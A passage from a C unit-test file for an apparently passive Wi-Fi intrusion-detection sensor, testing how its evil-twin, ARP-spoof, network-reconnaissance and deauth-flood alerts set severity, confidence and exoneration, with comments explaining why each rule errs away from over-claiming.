    ASSERT(strstr(s.alerts[idx].detail, "wired=?")        != NULL);

    /* The undeclared OPEN clone of the same name is an impersonator. */
    uint8_t rogue[6] = {0x99,0x88,0x77,0x66,0x55,0x44};
    alerts_clear();
    sloth_state_t t; seed_state(&t);
    add_beacon(&t, "CorpWiFi", rogue,  "OPEN");
    add_beacon(&t, "CorpWiFi", strong, "WPA2");
    alerts_update(&t);
    int jdx = find_alert(&t, ALERT_TYPE_EVIL_TWIN);
    ASSERT(jdx >= 0);
    ASSERT_EQ((int)t.alerts[jdx].sev, (int)ALERT_SEV_CRIT);
    ASSERT_EQ((int)t.alerts[jdx].ap_class, (int)TWIN_CLASS_IMPERSONATOR);
    no_inventory();
}

/* The weak/strong CRIT branch with no inventory stays UNKNOWN rather
 * than claiming `impostor`, and that is deliberate (#89 slice 3).
 *
 * An OPEN BSS beside a protected one under a single SSID is a strong
 * *inference* — it is why the branch is CRIT at ~85 % confidence and
 * why the detail says "suspected impersonation". It is not a
 * categorical answer to "whose radio is that": a hotel running
 * `Hotel-WiFi` open in the lobby and WPA2 in the rooms produces the
 * same two beacons, and with nothing declared sloth cannot tell that
 * from an evil twin. The severity, the confidence and the wording are
 * all unchanged — only the categorical label is withheld, which is the
 * direction this issue asks the detector to err in. */
static void test_weak_strong_without_inventory_class_stays_unknown(void) {
    uint8_t strong[6]  = {0xa8,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t open_ap[6] = {0x99,0x88,0x77,0x66,0x55,0x44};

    wired_attach_clear();
    no_inventory();
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon(&s, "Cafe-Net", open_ap, "OPEN");
    add_beacon(&s, "Cafe-Net", strong,  "WPA2");
    alerts_update(&s);

    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "suspected impersonation") != NULL);
    ASSERT_EQ((int)s.alerts[idx].ap_class, (int)TWIN_CLASS_UNKNOWN);
    ASSERT(strstr(s.alerts[idx].detail, "class=?") != NULL);
}

static wired_attach_t alert_wire_says_attached(const uint8_t bssid[6],
                                               void *ctx) {
    (void)bssid; (void)ctx;
    return WIRED_ATTACH_ATTACHED;
}

/* The hook reaching the alert: register a correlator and the accused
 * half's wired state lands on the record and in the detail a human
 * reads. This is the seam the issue asked to be left open, exercised
 * end to end — and the only route by which `wired=yes` can ever
 * appear. */
static void test_twin_alert_correlator_supplies_wired_state(void) {
    uint8_t declared[6] = {0xa8,0xbb,0xcc,0x00,0x11,0x22};
    uint8_t rogue[6]    = {0x99,0x88,0x77,0x66,0x55,0x44};

    wired_attach_clear();
    ASSERT_EQ(use_inventory(INV_CORP), 1);
    wired_attach_register(alert_wire_says_attached, NULL);
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", declared, "WPA2");
    add_beacon(&s, "CorpWiFi", rogue,    "WPA2");
    alerts_update(&s);

    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].wired_attach, (int)WIRED_ATTACH_ATTACHED);
    ASSERT(strstr(s.alerts[idx].detail, "wired=yes") != NULL);
    /* Separate axes: knowing it is on the wire did not move the class,
     * the severity or the confidence. */
    ASSERT_EQ((int)s.alerts[idx].ap_class, (int)TWIN_CLASS_IMPERSONATOR);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);

    wired_attach_clear();
    no_inventory();
}

/* Rules that are not about an AP pair carry neither axis. A blanket
 * class would label 60 rules that classified nothing, the same reason
 * `confidence` and `inventory` are omitted rather than zeroed. */
static void test_non_pair_rules_carry_no_pair_axes(void) {
    wired_attach_clear();
    no_inventory();
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    seed_arp(&s, "10.0.0.1", 0xa8, 0xbb, 0xcc, 0xdd, 0xee, 0x01);
    /* 0x12, not 0x11: the low bit of the first octet is the I/G bit, and
     * rule_arp_spoof correctly ignores a group-addressed sender. */
    seed_arp(&s, "10.0.0.1", 0x12, 0x22, 0x33, 0x44, 0x55, 0x02);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ARP_SPOOF);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].ap_class, (int)TWIN_CLASS_UNKNOWN);
    ASSERT_EQ((int)s.alerts[idx].wired_attach, (int)WIRED_ATTACH_UNKNOWN);
    ASSERT(strstr(s.alerts[idx].detail, "class=") == NULL);
    ASSERT(strstr(s.alerts[idx].detail, "wired=") == NULL);
}

/* ── operator-designated networks (#52) ─────────────────────
 *
 * Every test here clears the designation tables first: they are
 * process-wide, and a leaked designation would silently change the
 * severity of unrelated flood tests. */

static void add_pnl(sloth_state_t *s, const uint8_t mac[6],
                    const char *ssid) {
    pnl_client_t *c = &s->pnl_clients[s->pnl_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac, mac, 6);
    snprintf(c->ssids[0], 33, "%s", ssid);
    c->ssid_count  = 1;
    c->probe_count = 12;
}

static void add_assoc_entry(sloth_state_t *s, const uint8_t sta[6],
                            const uint8_t bssid[6], const char *ssid) {
    assoc_t *a = &s->assocs[s->assoc_count++];
    memset(a, 0, sizeof(*a));
    memcpy(a->sta_mac, sta, 6);
    memcpy(a->bssid,   bssid, 6);
    snprintf(a->ssid, sizeof(a->ssid), "%s", ssid);
    a->source = ASSOC_SRC_EAPOL;
}

/* The headline case: a device out there remembers the operator's
 * network by name and is not on it.
 *
 * #94 changed what this asserts, deliberately. The version before it
 * pinned ALERT_SEV_WARN for a bare "remembers the name" observation and
 * the rule's own comment already conceded that "a former guest's phone
 * produces it honestly" — so the assertion was pinning the over-claim,
 * not guarding against a regression. A returning employee, a roaming
 * device and an incomplete capture all satisfy the same precondition.
 * Uncorroborated it is now LOW with a low confidence, and the detail
 * describes the observation ("probed for") instead of naming an intent. */
static void test_my_net_recon_uncorroborated_is_low_and_unqualified(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_pnl(&s, mac, "CorpWiFi");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
    ASSERT(strstr(s.alerts[idx].detail, "02:aa:bb:cc:dd:ee") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "CorpWiFi") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "probed for") != NULL);
    /* No corroboration, so nothing here may be called reconnaissance. */
    ASSERT(strstr(s.alerts[idx].detail, "recon") == NULL);
    ASSERT(s.alerts[idx].confidence > 0);
    ASSERT_LT(s.alerts[idx].confidence, 50);
    /* The type id and the dedup key are part of the external contract
     * and do not move with the wording (MISSION §4.3). */
    ASSERT_STR(s.alerts[idx].title, "MY_NET_RECON");
    ASSERT(strstr(s.alerts[idx].key, "myrecon:02:aa:bb:cc:dd:ee") != NULL);
}

/* Corroboration is a positive observation, and sustained repeated
 * probing is one: a device that keeps asking for the network by name
 * over ten minutes is doing something a passer-by does not. */
static void test_my_net_recon_sustained_probing_is_corroborated(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_pnl(&s, mac, "CorpWiFi");
    time_t now = time(NULL);
    s.pnl_clients[0].first_seen  = now - 900;
    s.pnl_clients[0].last_seen   = now;
    s.pnl_clients[0].probe_count = 60;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "recon") != NULL);
    ASSERT_GT(s.alerts[idx].confidence, 40);
    /* Still a hypothesis about a radio — never about a person, and
     * never certain. */
    ASSERT_LT(s.alerts[idx].confidence, 100);
    ASSERT(strstr(s.alerts[idx].detail, "person") == NULL);
}

/* A device naming more than one designated network is the second
 * corroborator: knowing two of the operator's SSIDs is not what a
 * passing stranger's phone carries. */
static void test_my_net_recon_multiple_designated_ssids_corroborate(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_ssid("CorpGuest");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    pnl_client_t *c = &s.pnl_clients[s.pnl_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac, mac, 6);
    snprintf(c->ssids[0], 33, "CorpWiFi");
    snprintf(c->ssids[1], 33, "CorpGuest");
    c->ssid_count  = 2;
    c->probe_count = 4;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "recon") != NULL);
}

/* A randomised MAC is default behaviour on every current handset, so it
 * describes the phone population and not an adversary. On its own it
 * must not corroborate anything. */
static void test_my_net_recon_random_mac_alone_does_not_corroborate(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};   /* locally administered */
    add_pnl(&s, mac, "CorpWiFi");
    s.pnl_clients[0].mac_random = 1;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_LOW);
}

/* Regression from #94: the probing MAC and the associating MAC are the
 * same radio. A handset probes with a rotating address and associates
 * with its per-network one; matching on the exact MAC missed that and
 * accused the operator's own associated device. The correlation the
 * seqnum tracker already publishes is the link. */
static void test_my_net_recon_randomised_probe_with_real_assoc_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t probe_mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t real_mac[6]  = {0xa0,0xb1,0xc2,0xd3,0xe4,0xf5};
    uint8_t bssid[6]     = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_pnl(&s, probe_mac, "CorpWiFi");
    s.pnl_clients[0].first_seen  = time(NULL) - 900;
    s.pnl_clients[0].last_seen   = time(NULL);
    s.pnl_clients[0].probe_count = 60;
    /* The real address is on the designated network. */
    add_assoc_entry(&s, real_mac, bssid, "CorpWiFi");
    /* ...and the correlator ties the two addresses to one radio. */
    seqnum_correlation_t *c =
        &s.seqnum_correlations[s.seqnum_correlation_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac_a, probe_mac, 6);
    memcpy(c->mac_b, real_mac,  6);
    c->mac_a_random = 1;
    c->gap = 2; c->fwd_gap = 2; c->confidence = 70;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* Same case, correlation stored the other way round — the pair is
 * unordered and the exoneration must not depend on which slot won. */
static void test_my_net_recon_correlated_assoc_either_slot(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t probe_mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t real_mac[6]  = {0xa0,0xb1,0xc2,0xd3,0xe4,0xf5};
    uint8_t bssid[6]     = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_pnl(&s, probe_mac, "CorpWiFi");
    add_assoc_entry(&s, real_mac, bssid, "CorpWiFi");
    seqnum_correlation_t *c =
        &s.seqnum_correlations[s.seqnum_correlation_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac_a, real_mac,  6);
    memcpy(c->mac_b, probe_mac, 6);
    c->gap = 2; c->fwd_gap = 2; c->confidence = 70;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* A correlation to a MAC that is associated to *somebody else's*
 * network exonerates nothing. */
static void test_my_net_recon_correlated_foreign_assoc_still_fires(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t probe_mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t real_mac[6]  = {0xa0,0xb1,0xc2,0xd3,0xe4,0xf5};
    uint8_t foreign[6]   = {0x99,0x88,0x77,0x66,0x55,0x44};
    add_pnl(&s, probe_mac, "CorpWiFi");
    add_assoc_entry(&s, real_mac, foreign, "Cafe-Net");
    seqnum_correlation_t *c =
        &s.seqnum_correlations[s.seqnum_correlation_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac_a, probe_mac, 6);
    memcpy(c->mac_b, real_mac,  6);
    c->gap = 2; c->fwd_gap = 2; c->confidence = 70;
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON) >= 0);
}

/* The operator's roster is the answer to "returning employee". A device
 * the operator wrote down as theirs is not reconnoitring them. */
static void test_my_net_recon_rostered_device_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_known_mac("a0:b1:c2:d3:e4:f5");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0xa0,0xb1,0xc2,0xd3,0xe4,0xf5};
    add_pnl(&s, mac, "CorpWiFi");
    s.pnl_clients[0].first_seen  = time(NULL) - 900;
    s.pnl_clients[0].last_seen   = time(NULL);
    s.pnl_clients[0].probe_count = 60;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* Association is the exoneration — the operator's own users all
 * remember the network and must not each raise an alert. */
static void test_my_net_recon_associated_client_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6]   = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_pnl(&s, mac, "CorpWiFi");
    add_assoc_entry(&s, mac, bssid, "CorpWiFi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* Exoneration by designated BSSID too, so an operator who designated
 * only BSSIDs still gets the association carve-out. */
static void test_my_net_recon_assoc_by_designated_bssid_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    ownership_add_bssid("aa:bb:cc:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6]   = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_pnl(&s, mac, "CorpWiFi");
    /* Assoc row carries a different SSID string but our BSSID. */
    add_assoc_entry(&s, mac, bssid, "");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* Someone else's client associated to someone else's AP must not
 * exonerate our probing stranger. */
static void test_my_net_recon_unrelated_assoc_still_fires(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6]     = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t other[6]   = {0x02,0x11,0x22,0x33,0x44,0x55};
    uint8_t foreign[6] = {0x99,0x88,0x77,0x66,0x55,0x44};
    add_pnl(&s, mac, "CorpWiFi");
    add_assoc_entry(&s, other, foreign, "Cafe-Net");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON) >= 0);
}

/* A client remembering somebody else's network is not our business. */
static void test_my_net_recon_other_ssid_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_pnl(&s, mac, "Starbucks");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* Nothing designated -> the rule is inert. This is the default for
 * every existing deployment, so it must cost nothing and fire nothing. */
static void test_my_net_recon_no_designation_no_fire(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_pnl(&s, mac, "CorpWiFi");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* Match must scan the whole PNL, not just slot 0. */
static void test_my_net_recon_matches_any_pnl_slot(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    pnl_client_t *c = &s.pnl_clients[s.pnl_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac, mac, 6);
    snprintf(c->ssids[0], 33, "Starbucks");
    snprintf(c->ssids[1], 33, "Airport-Free");
    snprintf(c->ssids[2], 33, "CorpWiFi");
    c->ssid_count = 3;
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON) >= 0);
}

/* An ssid_count larger than the array must not walk off the end. */
static void test_my_net_recon_clamps_ssid_count(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CorpWiFi");
    sloth_state_t s; seed_state(&s);
    uint8_t mac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_pnl(&s, mac, "Starbucks");
    s.pnl_clients[0].ssid_count = MAX_PNL_SSIDS_PER_CLI + 50;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* ── the sensor accuses its own card (#183) ───────────────
 *
 * Reference host, 2026-11-03: the managed Wi-Fi card's background scan
 * probes for the SSID it is associated to, on another channel, and the
 * rule read that as 330 WARN incidents of reconnaissance against the
 * operator. Every input was correct — a wpa_supplicant scan cadence
 * satisfies "sustained probing" on its own — and the host already knew
 * the address was its own, from the iface records it polls every tick. */

/* One iface row, as st_platform_net hands them to the roster. */
static void recon_self_iface(sloth_state_t *s, const uint8_t mac[6],
                             const char *name, iface_mode_t mode) {
    iface_stat_t *f = &s->ifaces[s->iface_count++];
    memset(f, 0, sizeof(*f));
    snprintf(f->name, sizeof(f->name), "%s", name);
    memcpy(f->mac, mac, 6);
    f->mode = mode;
    ownership_self_sync_ifaces(s->ifaces, s->iface_count);
}

/* The issue's first fixture: an iface record naming MAC X, then 25
 * directed probes from X for the designated SSID over 700 s — past
 * recon.sustain_s (600) and recon.sustain_probes (20), so the
 * corroborated WARN branch is what would fire. Mutation-proved by
 * removing the roster consultation in rule_my_network_recon, which
 * reddens this with a WARN; see the #183 commit body. */
static void test_my_net_recon_self_iface_mac_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    sloth_state_t s; seed_state(&s);
    uint8_t own[6] = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    recon_self_iface(&s, own, "wlan0", IFACE_MODE_WIFI);
    add_pnl(&s, own, "CeilingCatHD");
    time_t now = time(NULL);
    s.pnl_clients[0].first_seen  = now - 700;
    s.pnl_clients[0].last_seen   = now;
    s.pnl_clients[0].probe_count = 25;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* The monitor radio's own address is on the same host and reaches the
 * air through the same rules, so it is rostered too — the issue says
 * "all of them, not only the managed Wi-Fi card". */
static void test_my_net_recon_self_monitor_radio_no_fire(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    sloth_state_t s; seed_state(&s);
    uint8_t mon[6] = {0x00,0xc0,0xca,0xbb,0x51,0x82};
    recon_self_iface(&s, mon, "alfa0", IFACE_MODE_MONITOR);
    add_pnl(&s, mon, "CeilingCatHD");
    s.pnl_clients[0].probe_count = 25;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* The roster must stay an identity check and not a blanket silence: a
 * stranger probing the same SSID on a host that rostered itself is
 * still reported. Without this, the test above would pass just as
 * happily if the rule had stopped firing altogether. */
static void test_my_net_recon_stranger_still_fires_beside_self(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    sloth_state_t s; seed_state(&s);
    uint8_t own[6]      = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    uint8_t stranger[6] = {0x99,0x88,0x77,0x66,0x55,0x44};
    recon_self_iface(&s, own, "wlan0", IFACE_MODE_WIFI);
    add_pnl(&s, own, "CeilingCatHD");
    add_pnl(&s, stranger, "CeilingCatHD");
    s.pnl_clients[1].first_seen  = time(NULL) - 700;
    s.pnl_clients[1].last_seen   = time(NULL);
    s.pnl_clients[1].probe_count = 25;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "99:88:77:66:55:44") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "24:41:8c:30:97:a1") == NULL);
    /* One finding, not two: the self row must not have minted a key. */
    int n = 0;
    for (int i = 0; i < s.alert_count; i++)
        if (s.alerts[i].type == ALERT_TYPE_MY_NETWORK_RECON) n++;
    ASSERT_EQ(n, 1);
}

/* The randomised-sibling case from the issue's test plan, on a self
 * address: the card scans with a locally administered MAC while its
 * real one is associated, and the exoneration that catches it is the
 * existing seqnum-sibling rule — not the self roster, which holds only
 * the addresses the iface records name. This passes before #183 too;
 * it is here so the roster work cannot quietly break that path, and it
 * is the one case the roster alone does not cover. */
static void test_my_net_recon_self_randomised_sibling_still_exonerated(void) {
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    sloth_state_t s; seed_state(&s);
    uint8_t own[6]    = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    uint8_t random[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    uint8_t bssid[6]  = {0x28,0x25,0x5f,0x19,0x0e,0x18};
    recon_self_iface(&s, own, "wlan0", IFACE_MODE_WIFI);
    add_pnl(&s, random, "CeilingCatHD");
    s.pnl_clients[0].mac_random  = 1;
    s.pnl_clients[0].first_seen  = time(NULL) - 700;
    s.pnl_clients[0].last_seen   = time(NULL);
    s.pnl_clients[0].probe_count = 25;
    add_assoc_entry(&s, own, bssid, "CeilingCatHD");
    seqnum_correlation_t *c =
        &s.seqnum_correlations[s.seqnum_correlation_count++];
    memset(c, 0, sizeof(*c));
    memcpy(c->mac_a, random, 6);
    memcpy(c->mac_b, own,    6);
    c->mac_a_random = 1;
    c->gap = 2; c->fwd_gap = 2; c->confidence = 70;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON), -1);
}

/* ── exoneration freshness (#183 item 3) ──────────────────
 *
 * The reference host's association was last seen 1793728967 and the
 * escalation came 33 minutes later: the live assoc row had aged out
 * while the scan probes kept the PNL row alive, so the corroboration
 * outran the evidence that answered it. A persisted association inside
 * the same window the corroboration is measured over is the same fact,
 * recorded. */

#ifdef WITH_SQLITE
/* A fixed clock, so the window boundary is exact rather than a race
 * with the host's second hand. */
#define RECON_DB_NOW ((time_t)1793730000)
static time_t recon_db_wall(void) { return RECON_DB_NOW; }

/* Persist one association for `sta` at `when`, through the real writer. */
static void recon_db_assoc(const uint8_t sta[6], const uint8_t bssid[6],
                           const char *ssid, time_t when) {
    sloth_state_t s; memset(&s, 0, sizeof(s));
    assoc_t *a = &s.assocs[s.assoc_count++];
    memcpy(a->sta_mac, sta, 6);
    memcpy(a->bssid,   bssid, 6);
    snprintf(a->ssid, sizeof(a->ssid), "%s", ssid);
    a->source     = ASSOC_SRC_EAPOL;
    a->first_seen = when;
    a->last_seen  = when;
    db_tick(&s, when);
}

/* Seed a database holding one association for `sta` at `assoc_ts`, then
 * run the rule on a state whose live assoc table is empty and whose PNL
 * row is corroborated. Returns the alert index (-1 = exonerated). */
static int recon_db_case(time_t assoc_ts) {
    uint8_t sta[6]   = {0x24,0x41,0x8c,0x30,0x97,0xa1};
    uint8_t bssid[6] = {0x28,0x25,0x5f,0x19,0x0e,0x18};
    char path[TEST_TMP_MAX];
    test_tmp_path(path, sizeof(path), "sloth_reconassoc_XXXXXX");
    int fd = mkstemp(path);
    if (fd >= 0) close(fd);
    unlink(path);
    db_close();
    ASSERT_EQ(db_open(path), 1);
    recon_db_assoc(sta, bssid, "CeilingCatHD", assoc_ts);

    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    sloth_clock_test_set(NULL, recon_db_wall);
    sloth_state_t s; seed_state(&s);
    add_pnl(&s, sta, "CeilingCatHD");
    s.pnl_clients[0].first_seen  = RECON_DB_NOW - 700;
    s.pnl_clients[0].last_seen   = RECON_DB_NOW;
    s.pnl_clients[0].probe_count = 25;
    /* Nothing in the live table: this is the aged-out case. */
    ASSERT_EQ(s.assoc_count, 0);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    sloth_clock_test_set(NULL, NULL);
    db_close();
    unlink(path);
    return idx;
}

/* Inside recon.sustain_s (600 s): the association is as fresh as the
 * probing the rule is about to call corroborated, so it exonerates. */
static void test_my_net_recon_db_assoc_within_window_no_fire(void) {
    ASSERT_EQ(recon_db_case(RECON_DB_NOW - 300), -1);
}

/* Older than the window: a device that was on the network last week and
 * is probing for it now is exactly the "returning device" lead this
 * rule exists to report, so the stale row must not exonerate it. */
static void test_my_net_recon_db_assoc_older_than_window_fires(void) {
    int idx = recon_db_case(RECON_DB_NOW - 7 * 86400);
    ASSERT(idx >= 0);
}
#endif /* WITH_SQLITE */

/* With no database there is no persisted association to consult, and
 * the rule must behave exactly as it did before #183 rather than
 * exonerate on a failed query. */
static void test_my_net_recon_without_a_database_still_fires(void) {
    db_close();
    alerts_clear(); ownership_clear();
    ownership_add_ssid("CeilingCatHD");
    sloth_state_t s; seed_state(&s);
    uint8_t sta[6] = {0x99,0x88,0x77,0x66,0x55,0x44};
    add_pnl(&s, sta, "CeilingCatHD");
    s.pnl_clients[0].first_seen  = time(NULL) - 700;
    s.pnl_clients[0].last_seen   = time(NULL);
    s.pnl_clients[0].probe_count = 25;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MY_NETWORK_RECON);
    ASSERT(idx >= 0);
    if (idx >= 0) ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* ── flood severity scoping (#52) ───────────────────────── */

static void test_deauth_flood_on_my_bssid_escalates_crit(void) {
    alerts_clear(); ownership_clear();
    ownership_add_bssid("aa:bb:cc:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x02,0x11,0x22,0x33,0x44,0x55};
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_deauth_flood_full(&s, dst, bssid, 7, 20);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "YOUR network") != NULL);
}

/* The same flood aimed elsewhere keeps its original severity — the
 * scoping must raise our case, not lower everyone else's. */
static void test_deauth_flood_elsewhere_stays_warn(void) {
    alerts_clear(); ownership_clear();
    ownership_add_bssid("aa:bb:cc:00:00:01");
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x02,0x11,0x22,0x33,0x44,0x55};
    uint8_t other[6] = {0x99,0x88,0x77,0x66,0x55,0x44};
    add_deauth_flood_full(&s, dst, other, 7, 20);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "YOUR network") == NULL);
}

/* With nothing designated, deauth severity is exactly as before. */
static void test_deauth_flood_no_designation_stays_warn(void) {
    alerts_clear(); ownership_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t dst[6]   = {0x02,0x11,0x22,0x33,0x44,0x55};
    uint8_t bssid[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    add_deauth_flood_full(&s, dst, bssid, 7, 20);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DEAUTH_FLOOD);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}


/* ── recurring transit (#54) ────────────────────────────── */

static void seed_transit(sloth_state_t *s, const uint8_t mac[6],
                         int passes, time_t now) {
    transit_device_t *d = &s->transits[s->transit_count++];
    memset(d, 0, sizeof(*d));
    memcpy(d->mac, mac, 6);
    for (int i = 0; i < passes; i++)
        d->pass_ts[d->pass_n++] = now - (long)(passes - 1 - i) * 1800;
